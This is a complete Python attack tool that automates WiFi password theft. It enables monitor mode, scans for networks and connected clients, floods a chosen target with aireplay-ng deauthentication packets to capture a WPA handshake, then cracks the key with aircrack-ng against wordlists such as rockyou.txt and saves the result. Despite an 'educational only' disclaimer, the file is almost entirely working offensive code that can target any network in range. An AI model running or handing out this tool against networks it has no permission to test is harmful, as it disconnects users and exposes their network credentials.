#!/usr/bin/env python3
"""
WiFi Handshake Capture & Crack - EDUCATIONAL PURPOSES ONLY
USE ONLY ON NETWORKS YOU OWN

1. DEAUTH - Disconnect client from network
2. HANDSHAKE - Capture WPA handshake during reconnection
3. CRACK - Crack password using available wordlists
"""

import subprocess
import re
import os
import time
import sys
import signal
from datetime import datetime

# Colors
def colored(text, color=None, attrs=None):
    colors = {
        'red': '\033[91m', 
        'green': '\033[92m', 
        'yellow': '\033[93m', 
        'blue': '\033[94m', 
        'cyan': '\033[96m', 
        'white': '\033[97m',
        'purple': '\033[95m',
        'end': '\033[0m'
    }
    bold = '\033[1m' if attrs and 'bold' in attrs else ''
    return f"{bold}{colors.get(color, '')}{text}{colors['end']}"

# Global variables
monitor_iface = ""
handshake_captured = False
handshake_file = ""
password_found = False
cracked_password = ""
wordlist_used = ""

def cleanup():
    global monitor_iface
    print(colored("\n[*] Cleaning up...", "blue"))
    try:
        if monitor_iface:
            subprocess.run(["sudo", "airmon-ng", "stop", monitor_iface], 
                          capture_output=True, check=False)
    except:
        pass
    try:
        subprocess.run(["sudo", "systemctl", "restart", "NetworkManager"], 
                       capture_output=True, check=False)
    except:
        pass

def signal_handler(sig, frame):
    print(colored("\n\n[!] Stopped by user", "yellow"))
    cleanup()
    sys.exit(0)

signal.signal(signal.SIGINT, signal_handler)

def get_wireless_interfaces():
    """Detect ALL wireless interfaces including wlan0"""
    interfaces = []
    
    # Method 1: Using iwconfig
    try:
        result = subprocess.run(["iwconfig"], capture_output=True, text=True)
        lines = result.stdout.strip().split('\n')
        for line in lines:
            if line and not line.startswith(' '):
                iface = line.split()[0]
                if iface not in ['lo', 'docker', 'br-'] and not iface.startswith('veth'):
                    if 'no wireless extensions' not in line:
                        interfaces.append(iface)
    except:
        pass
    
    # Method 2: Using ip link
    try:
        result = subprocess.run(["ip", "link"], capture_output=True, text=True)
        matches = re.findall(r'^\d+:\s+(wlan|wlx|wlp|eth)[0-9a-zA-Z]+:', result.stdout, re.MULTILINE)
        for m in matches:
            iface = m.strip().rstrip(':')
            if iface not in interfaces:
                interfaces.append(iface)
    except:
        pass
    
    # Method 3: Check /sys/class/net
    try:
        net_dir = "/sys/class/net/"
        for iface in os.listdir(net_dir):
            if os.path.exists(os.path.join(net_dir, iface, "wireless")):
                if iface not in interfaces:
                    interfaces.append(iface)
    except:
        pass
    
    # Method 4: Check airmon-ng
    try:
        result = subprocess.run(["sudo", "airmon-ng"], capture_output=True, text=True)
        for line in result.stdout.split('\n'):
            if 'PHY' in line and 'Interface' not in line:
                parts = line.split()
                if len(parts) >= 2:
                    iface = parts[1]
                    if iface not in interfaces and iface not in ['lo']:
                        interfaces.append(iface)
    except:
        pass
    
    # Remove virtual interfaces
    interfaces = [i for i in interfaces if i != 'wlan' and i != 'lo' and i != 'dummy0']
    
    return list(set(interfaces))

def enable_monitor_mode(interface):
    global monitor_iface
    print(colored(f"\n[1] Enabling monitor mode on {interface}...", "blue"))
    
    try:
        subprocess.run(["sudo", "ip", "link", "set", interface, "up"], 
                       capture_output=True, check=False)
    except:
        pass
    
    subprocess.run(["sudo", "airmon-ng", "check", "kill"], 
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    result = subprocess.run(["sudo", "airmon-ng", "start", interface], 
                           capture_output=True, text=True)
    
    mon_match = re.search(r'phy[0-9]+\s+([a-zA-Z0-9]+mon)', result.stdout)
    if mon_match:
        monitor_iface = mon_match.group(1)
        print(colored(f"[✓] Monitor mode: {monitor_iface}", "green"))
        return monitor_iface
    
    mon_match2 = re.search(r'([a-zA-Z0-9]+mon)', result.stdout)
    if mon_match2:
        monitor_iface = mon_match2.group(1)
        print(colored(f"[✓] Monitor mode: {monitor_iface}", "green"))
        return monitor_iface
    
    try:
        subprocess.run(["sudo", "iw", "dev", f"{interface}mon", "del"], 
                      capture_output=True, check=False)
        result2 = subprocess.run(["sudo", "iw", "dev", interface, "interface", "add", 
                                 f"{interface}mon", "type", "monitor"], 
                                capture_output=True, text=True)
        if result2.returncode == 0:
            subprocess.run(["sudo", "ip", "link", "set", f"{interface}mon", "up"], 
                          capture_output=True, check=False)
            monitor_iface = f"{interface}mon"
            print(colored(f"[✓] Monitor mode: {monitor_iface} (iw method)", "green"))
            return monitor_iface
    except Exception as e:
        print(colored(f"[!] iw method error: {e}", "red"))
    
    print(colored("[!] Failed to enable monitor mode", "red"))
    return None

def scan_networks(interface):
    print(colored("\n[2] Scanning for WiFi networks... (20 seconds)", "blue"))
    print(colored("[*] Press Ctrl+C to stop scanning", "yellow"))
    
    for f in os.listdir():
        if f.startswith("scan-01.csv"):
            try:
                os.remove(f)
            except:
                pass
    
    cmd = ["sudo", "airodump-ng", "-w", "scan", "--output-format", "csv", interface]
    process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    for i in range(20, 0, -1):
        print(f"\r[*] Scanning... {i} seconds remaining", end="")
        time.sleep(1)
    print("\r[*] Scan complete!                     ")
    
    process.terminate()
    time.sleep(2)
    
    networks = []
    for file in os.listdir():
        if file.startswith("scan-01.csv"):
            try:
                with open(file, 'r') as f:
                    lines = f.readlines()
                    for line in lines:
                        if "Station MAC" in line or "BSSID" in line:
                            continue
                        parts = line.strip().split(',')
                        if len(parts) >= 14:
                            bssid = parts[0].strip()
                            if re.match(r'([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}', bssid.upper()):
                                essid = parts[13].strip()
                                if essid and essid != '' and essid != '(hidden)':
                                    if 'WPA3' not in parts[5]:
                                        networks.append({
                                            'bssid': bssid,
                                            'channel': parts[3].strip(),
                                            'essid': essid,
                                            'power': parts[8].strip(),
                                            'encryption': parts[5].strip()
                                        })
            except:
                pass
            os.remove(file)
    
    return networks

def find_clients(interface, bssid, channel):
    print(colored(f"\n[3] Finding connected clients on channel {channel}... (15 seconds)", "blue"))
    
    temp_file = f"client_{int(time.time())}"
    cmd = ["sudo", "airodump-ng", "-c", str(channel), "--bssid", bssid, 
           "-w", temp_file, "--output-format", "csv", interface]
    
    process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    for i in range(15, 0, -1):
        print(f"\r[*] Finding clients... {i} seconds remaining", end="")
        time.sleep(1)
    print("\r[*] Client scan complete!             ")
    
    process.terminate()
    time.sleep(2)
    
    clients = []
    for file in os.listdir():
        if file.startswith(temp_file) and file.endswith(".csv"):
            try:
                with open(file, 'r') as f:
                    lines = f.readlines()
                    in_clients = False
                    for line in lines:
                        if "Station MAC" in line:
                            in_clients = True
                            continue
                        if in_clients and line.strip():
                            parts = line.strip().split(',')
                            if len(parts) >= 1:
                                mac = parts[0].strip()
                                if re.match(r'([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}', mac.upper()):
                                    if mac.upper() != bssid.upper():
                                        clients.append(mac)
            except:
                pass
            os.remove(file)
    
    return clients

def find_wordlists():
    """Find all available wordlists in /usr/share/wordlists/"""
    wordlists = []
    wordlist_dir = "/usr/share/wordlists/"
    
    print(colored("\n[*] Scanning for wordlists...", "blue"))
    
    # Check if directory exists
    if not os.path.exists(wordlist_dir):
        print(colored("[!] Wordlist directory not found!", "red"))
        return wordlists
    
    # Walk through the directory
    for root, dirs, files in os.walk(wordlist_dir):
        for file in files:
            filepath = os.path.join(root, file)
            # Check if it's a text file or wordlist
            if file.endswith('.txt') or file.endswith('.lst') or file == 'rockyou.txt':
                # Get size in MB
                try:
                    size = os.path.getsize(filepath) / (1024 * 1024)
                    if size > 0.1:  # Only include files > 100KB
                        wordlists.append({
                            'name': file,
                            'path': filepath,
                            'size': round(size, 2)
                        })
                except:
                    pass
    
    # Sort by size (smaller first for faster testing)
    wordlists.sort(key=lambda x: x['size'])
    
    return wordlists

def display_wordlists(wordlists):
    """Display available wordlists"""
    print(colored("\n" + "="*60, "cyan"))
    print(colored("  AVAILABLE WORDLISTS", "white", attrs=["bold"]))
    print(colored("="*60, "cyan"))
    print(colored("\n  # │ WORDLIST NAME                    │ SIZE (MB)", "white"))
    print(colored("  " + "-"*55, "white"))
    
    for idx, wl in enumerate(wordlists):
        name = wl['name'][:30]  # Truncate long names
        if len(wl['name']) > 30:
            name = name + "..."
        print(f"  {idx:2} │ {name:30} │ {wl['size']:8} MB")
    
    print(colored("  " + "-"*55, "white"))
    print(colored(f"  Total: {len(wordlists)} wordlists found", "green"))

def crack_password(handshake_file, wordlist_path):
    """Crack password using selected wordlist"""
    global password_found, cracked_password, wordlist_used
    
    print(colored("\n[7] Cracking password with wordlist...", "blue"))
    print(colored(f"[*] Using: {wordlist_path}", "yellow"))
    
    cap_file = f"{handshake_file}-01.cap"
    if not os.path.exists(cap_file):
        print(colored("[!] Handshake file not found!", "red"))
        return
    
    # Check if wordlist exists
    if not os.path.exists(wordlist_path):
        print(colored("[!] Wordlist not found!", "red"))
        return
    
    # Get wordlist size
    try:
        size = os.path.getsize(wordlist_path) / (1024 * 1024)
        print(colored(f"[*] Wordlist size: {size:.2f} MB", "yellow"))
    except:
        pass
    
    print(colored("[*] Cracking... (this may take a few minutes)", "blue"))
    print(colored("[*] Look for 'KEY FOUND' below\n", "blue"))
    
    cmd_crack = ["sudo", "aircrack-ng", "-w", wordlist_path, cap_file]
    
    try:
        crack = subprocess.Popen(cmd_crack, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        for line in crack.stdout:
            print(line.strip())
            if "KEY FOUND" in line:
                password_found = True
                wordlist_used = wordlist_path
                match = re.search(r'KEY FOUND!\s*\[\s*([^\]]+)\s*\]', line)
                if match:
                    cracked_password = match.group(1)
                    print(colored("\n" + "🎉"*40, "green", attrs=["bold"]))
                    print(colored(f"  KEY FOUND = {cracked_password}", "green", attrs=["bold"]))
                    print(colored("🎉"*40, "green", attrs=["bold"]))
                    
                    # Save password
                    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                    with open(f"password_{timestamp}.txt", 'w') as f:
                        f.write(f"ESSID: {essid}\n")
                        f.write(f"BSSID: {bssid}\n")
                        f.write(f"PASSWORD: {cracked_password}\n")
                        f.write(f"WORDLIST: {wordlist_path}\n")
                    print(colored(f"\n[*] Password saved to: password_{timestamp}.txt", "green"))
                    break
        crack.wait()
    except Exception as e:
        print(colored(f"[!] Error cracking: {e}", "red"))

def deauth_attack(interface, bssid, channel, essid, client_mac=None, wordlist_path=None):
    global handshake_captured, handshake_file, password_found, cracked_password
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    handshake_file = f"handshake_{timestamp}"
    
    print(colored("\n" + "="*60, "cyan"))
    print(colored("  STARTING ATTACK", "white", attrs=["bold"]))
    print(colored("="*60, "cyan"))
    print(colored(f"\n[4] Target Information:", "blue"))
    print(colored(f"    ESSID: {essid}", "yellow"))
    print(colored(f"    BSSID: {bssid}", "yellow"))
    print(colored(f"    Channel: {channel}", "yellow"))
    if client_mac:
        print(colored(f"    Client: {client_mac}", "green"))
    if wordlist_path:
        print(colored(f"    Wordlist: {os.path.basename(wordlist_path)}", "purple"))
    
    # STEP 1: Start handshake capture
    print(colored("\n[5] Starting handshake capture...", "blue"))
    cmd_capture = ["sudo", "airodump-ng", "-c", str(channel), "--bssid", bssid,
                   "-w", handshake_file, "--output-format", "cap", interface]
    
    capture_process = subprocess.Popen(cmd_capture, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(3)
    
    # STEP 2: Send deauth packets
    print(colored("\n[6] Sending deauth packets...", "blue"))
    print(colored("[*] Your device will disconnect and reconnect", "yellow"))
    print(colored("[*] Handshake will be captured during reconnection", "green"))
    print(colored("[*] Press Ctrl+C to stop\n", "yellow"))
    
    attempts = 0
    while not handshake_captured and attempts < 8:
        attempts += 1
        print(colored(f"\n[*] Deauth attempt {attempts}/8...", "blue"))
        
        cmd_deauth = ["sudo", "aireplay-ng", "--deauth", "100", "-a", bssid]
        if client_mac:
            cmd_deauth.extend(["-c", client_mac])
        cmd_deauth.append(interface)
        
        try:
            process = subprocess.Popen(cmd_deauth, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
            for line in process.stdout:
                if "Deauth" in line:
                    print(colored(f"[+] {line.strip()}", "green"))
            process.wait()
        except:
            pass
        
        time.sleep(3)
        
        # Check for handshake
        cap_file = f"{handshake_file}-01.cap"
        if os.path.exists(cap_file):
            try:
                check = subprocess.run(["aircrack-ng", cap_file], capture_output=True, text=True)
                if "WPA" in check.stdout and "handshake" in check.stdout.lower():
                    handshake_captured = True
                    print(colored("\n[+] 🎉 HANDSHAKE CAPTURED! 🎉", "green", attrs=["bold"]))
                    break
            except:
                pass
    
    capture_process.terminate()
    time.sleep(2)
    
    # STEP 3: Crack password
    if handshake_captured and wordlist_path:
        crack_password(handshake_file, wordlist_path)

def main():
    global essid, bssid
    
    print("\033[38;2;255;69;0m" + r"""
 _____  _____  ______ _____       _______ ____  _____   _____ 
|  __ \|  __ \|  ____|  __ \   /\|__   __/ __ \|  __ \ / ____|
| |__) | |__) | |__  | |  | | /  \  | | | |  | | |__) | (___  
|  ___/|  _  /|  __| | |  | |/ /\ \ | | | |  | |  _  / \___ \ 
| |    | | \ \| |____| |__| / ____ \| | | |__| | | \ \ ____) |
|_|    |_|  \_\______|_____/_/    \_\_|  \____/|_|  \_\_____/ 
""" + "\033[0m")
    
    print(colored("\n" + "="*60, "cyan"))
    print(colored("  WIFI HANDSHAKE CAPTURE & CRACK", "white", attrs=["bold"]))
    print(colored("="*60, "cyan"))
    print(colored("  1. DEAUTH - Disconnect client", "yellow"))
    print(colored("  2. HANDSHAKE - Capture WPA handshake", "yellow"))
    print(colored("  3. CRACK - Password with wordlist", "yellow"))
    print(colored("="*60, "cyan"))
    
    # Check root
    if 'SUDO_UID' not in os.environ.keys():
        print(colored("[!] Run with: sudo python3 script.py", "red"))
        sys.exit(1)
    
    # Get interface
    print(colored("\n[*] Detecting wireless interfaces...", "blue"))
    
    try:
        subprocess.run(["sudo", "ip", "link", "set", "wlan0", "up"], 
                       capture_output=True, check=False)
    except:
        pass
    
    interfaces = get_wireless_interfaces()
    
    if not interfaces:
        print(colored("\n[!] No wireless interface found!", "red"))
        print(colored("\n[*] Troubleshooting:", "yellow"))
        print(colored("  1. Connect a WiFi adapter", "yellow"))
        print(colored("  2. Check: lsusb", "yellow"))
        print(colored("  3. Check: iwconfig", "yellow"))
        sys.exit(1)
    
    print(colored(f"\n[*] Found interfaces: {interfaces}", "green"))
    for i, iface in enumerate(interfaces):
        print(f"  {i} - {iface}")
    
    # Select interface
    if len(interfaces) == 1:
        interface = interfaces[0]
        print(colored(f"\n[*] Auto-selected: {interface}", "green"))
    else:
        while True:
            try:
                choice = int(input(colored("\nSelect interface number: ", "yellow")))
                interface = interfaces[choice]
                break
            except:
                print(colored("[!] Invalid", "red"))
    
    # Enable monitor mode
    mon_iface = enable_monitor_mode(interface)
    if not mon_iface:
        print(colored("\n[!] Monitor mode failed", "red"))
        print(colored("\n[*] Try manually:", "yellow"))
        print(colored(f"    sudo airmon-ng start {interface}", "yellow"))
        sys.exit(1)
    
    # Scan networks
    networks = scan_networks(mon_iface)
    
    if not networks:
        print(colored("\n[!] No networks found", "red"))
        print(colored("[*] Move closer to WiFi", "yellow"))
        cleanup()
        sys.exit(1)
    
    # Display networks
    print(colored("\n" + "="*60, "green"))
    print(colored("  AVAILABLE NETWORKS", "white", attrs=["bold"]))
    print(colored("="*60, "green"))
    print(colored("\n  # │ BSSID              │ CH │ POWER │ ESSID", "white"))
    print(colored("  " + "-"*55, "white"))
    
    for idx, net in enumerate(networks):
        power = net.get('power', '0')
        try:
            p = int(power)
            if p > -50:
                power_display = colored(f"{p}dBm", "green")
            elif p > -70:
                power_display = colored(f"{p}dBm", "yellow")
            else:
                power_display = colored(f"{p}dBm", "red")
        except:
            power_display = colored("N/A", "white")
        
        print(f"  {idx:2} │ {net['bssid']} │ {net['channel']:3} │ {power_display:7} │ {net['essid']}")
    
    print(colored("  " + "-"*55, "white"))
    
    # Select target
    while True:
        try:
            choice = int(input(colored(f"\nSelect network (0-{len(networks)-1}): ", "yellow")))
            if 0 <= choice < len(networks):
                target = networks[choice]
                break
        except:
            print(colored("[!] Invalid", "red"))
    
    essid = target['essid']
    bssid = target['bssid']
    
    print(colored(f"\n[*] Selected: {essid}", "green"))
    
    # Find wordlists
    wordlists = find_wordlists()
    
    if not wordlists:
        print(colored("\n[!] No wordlists found!", "red"))
        print(colored("[*] Install wordlists: sudo apt install wordlists", "yellow"))
        wordlist_path = None
    else:
        display_wordlists(wordlists)
        
        print(colored("\n[*] Select wordlist to use:", "blue"))
        print(colored("  0 - Use rockyou.txt (if available)", "green"))
        print(colored("  1-{n} - Use specific wordlist", "yellow"))
        print(colored("  q - Skip cracking (just capture handshake)", "red"))
        
        while True:
            choice = input(colored("\nSelect wordlist number (or 'q' to skip): ", "yellow"))
            
            if choice.lower() == 'q':
                wordlist_path = None
                break
            
            try:
                idx = int(choice)
                if 0 <= idx < len(wordlists):
                    # Try to use rockyou.txt if available
                    if idx == 0:
                        # Look for rockyou.txt specifically
                        rockyou = None
                        for wl in wordlists:
                            if wl['name'] == 'rockyou.txt':
                                rockyou = wl
                                break
                        if rockyou:
                            wordlist_path = rockyou['path']
                            print(colored(f"[✓] Using: {rockyou['name']}", "green"))
                        else:
                            # Use first wordlist
                            wordlist_path = wordlists[0]['path']
                            print(colored(f"[✓] Using: {wordlists[0]['name']}", "green"))
                    else:
                        wordlist_path = wordlists[idx]['path']
                        print(colored(f"[✓] Using: {wordlists[idx]['name']}", "green"))
                    break
                else:
                    print(colored("[!] Invalid selection", "red"))
            except ValueError:
                print(colored("[!] Invalid input", "red"))
    
    # Find clients
    clients = find_clients(mon_iface, bssid, int(target['channel']))
    
    client_mac = None
    if clients:
        print(colored(f"\n[✓] Found {len(clients)} client(s):", "green"))
        for i, client in enumerate(clients):
            print(f"  {i} - {client}")
        
        choice = input(colored("\nTarget specific client? (yes/no): ", "yellow"))
        if choice.lower() in ['yes', 'y']:
            try:
                idx = int(input(colored("Enter client number: ", "yellow")))
                if 0 <= idx < len(clients):
                    client_mac = clients[idx]
                    print(colored(f"[✓] Targeting: {client_mac}", "green"))
            except:
                pass
    else:
        print(colored("\n[!] No clients found", "yellow"))
        print(colored("[*] Make sure your device is connected to the network", "yellow"))
    
    # Confirm
    confirm = input(colored("\n[!] Start attack? (yes/no): ", "red"))
    if confirm.lower() not in ['yes', 'y']:
        cleanup()
        sys.exit(0)
    
    # Attack
    deauth_attack(mon_iface, bssid, int(target['channel']), essid, client_mac, wordlist_path)
    
    # Cleanup
    cleanup()
    
    # Final result
    if password_found and cracked_password:
        print(colored("\n" + "="*50, "green", attrs=["bold"]))
        print(colored(f"  KEY FOUND = {cracked_password}", "green", attrs=["bold"]))
        print(colored(f"  Wordlist Used: {os.path.basename(wordlist_used)}", "green"))
        print(colored("="*50, "green", attrs=["bold"]))
    elif handshake_captured and not password_found:
        print(colored("\n[*] Handshake captured but password not found in selected wordlist", "yellow"))
        if handshake_file:
            print(colored(f"[*] Handshake saved: {handshake_file}-01.cap", "green"))
            print(colored("[*] Try with a different wordlist:", "yellow"))
            print(colored(f"    aircrack-ng -w /path/to/wordlist.txt {handshake_file}-01.cap", "yellow"))
    else:
        print(colored("\n[*] No handshake captured", "red"))
        print(colored("[*] Make sure your device is connected to the network", "yellow"))

if __name__ == "__main__":
    main()
